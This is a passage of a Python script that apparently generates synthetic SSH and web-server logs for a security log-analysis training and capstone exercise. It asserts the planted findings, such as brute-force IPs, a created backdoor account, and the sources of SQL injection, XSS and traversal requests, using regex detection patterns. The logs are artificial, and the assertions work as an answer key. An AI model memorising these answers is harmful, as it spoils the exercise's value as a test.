            "ss-snapshot.txt": ss, "oncall-note.txt": note}


# ---------------------------------------------------------------- story checks

FROM = re.compile(r" from (\S+) port ")


def ssh_facts(auth):
    fails, users, out = Counter(), defaultdict(set), []
    for line in auth.splitlines():
        if "sshd[" not in line:
            continue
        if "Failed password for " in line:
            ip = FROM.search(line).group(1)
            fails[ip] += 1
            rest = line.split("Failed password for ", 1)[1]
            u = rest.split()[2] if rest.startswith("invalid user ") else rest.split()[0]
            users[ip].add(u)
        elif re.search(r"Accepted \S+ for ", line):
            ip = FROM.search(line).group(1)
            u = line.split(" for ", 1)[1].split()[0]
            if fails[ip] >= 10:
                out.append((ip, u, fails[ip]))
    return fails, users, out


def check_training(f):
    fails, users, saf = ssh_facts(f["auth.log"])
    big = {ip: n for ip, n in fails.items() if n >= 10}
    assert big == {"203.0.113.45": 120, "203.0.113.77": 41, "192.0.2.150": 25}, big
    assert max(n for ip, n in fails.items() if ip not in big) == 9
    assert {ip for ip, u in users.items() if len(u) >= 10} == {"192.0.2.150"}
    assert saf == [("203.0.113.77", "marco", 41), ("203.0.113.77", "support", 41)], saf
    auth = f["auth.log"]
    assert auth.count("Accepted ") == 8
    assert len(re.findall(r"COMMAND=", auth)) == 12
    assert "new user: name=support," in auth
    sudo_users = set(re.findall(r"sudo\[\d+\]:\s+(\S+) : TTY", auth))
    assert sudo_users == {"deploy", "anita", "marco"}, sudo_users
    n404 = Counter(l.split()[0] for l in f["access.log"].splitlines() if l.split('"')[2].split()[0] == "404")
    top = n404.most_common(3)
    assert top[0][0] == "203.0.113.45" and top[1][0] == "198.51.100.12" and top[2][1] < 20, top
    acc = f["access.log"]
    sqli = re.compile(r"union(\+|%20| )+(all(\+|%20| )+)?select|(%27|')(\+|%20| )*(or|and)(\+|%20| )|sleep\(", re.I)
    assert {l.split()[0] for l in acc.splitlines() if sqli.search(l.split('"')[1])} == {"203.0.113.99"}
    xss = re.compile(r"%3c(script|img|svg|body)|<script|onerror(%3d|=)|onload(%3d|=)|javascript(:|%3a)", re.I)
    assert {l.split()[0] for l in acc.splitlines() if xss.search(l.split('"')[1])} == {"198.51.100.200"}
    trav = re.compile(r"\.\.(/|%2f)|%2e%2e(/|%2f)", re.I)
    tr = [l for l in acc.splitlines() if trav.search(l.split('"')[1])]
    assert {l.split()[0] for l in tr} == {"203.0.113.77"}
    assert sum(1 for l in tr if l.split('"')[2].split()[0] == "200") == 3
    for l in f["known-good.log"].splitlines():
        req = l.split('"')[1]
        assert not (sqli.search(req) or xss.search(req) or trav.search(req)), l
    print("training story OK", file=sys.stderr)


def check_capstone(f):
    fails, users, saf = ssh_facts(f["auth.log"])
    assert saf == [], saf
    acc = [l for l in f["access.log"].splitlines()]
    trav200 = {l.split()[0] for l in acc if "../" in l.split('"')[1] and l.split('"')[2].split()[0] == "200"}
    accepted = set(re.findall(r"Accepted \S+ for \S+ from (\S+)", f["auth.log"]))
    assert trav200 & accepted == {"203.0.113.140"}, (trav200, accepted)
    print("capstone story OK", file=sys.stderr)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--scenario", choices=["training", "capstone"], required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--check", action="store_true", help="assert the story facts")
    a = ap.parse_args()
    files = training() if a.scenario == "training" else capstone()
    if a.check:
        (check_training if a.scenario == "training" else check_capstone)(files)
    for name, text in sorted(files.items()):
        path = os.path.join(a.out, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(text)
        print(f"{hashlib.sha256(text.encode()).hexdigest()}  {name}")


if __name__ == "__main__":
    main()
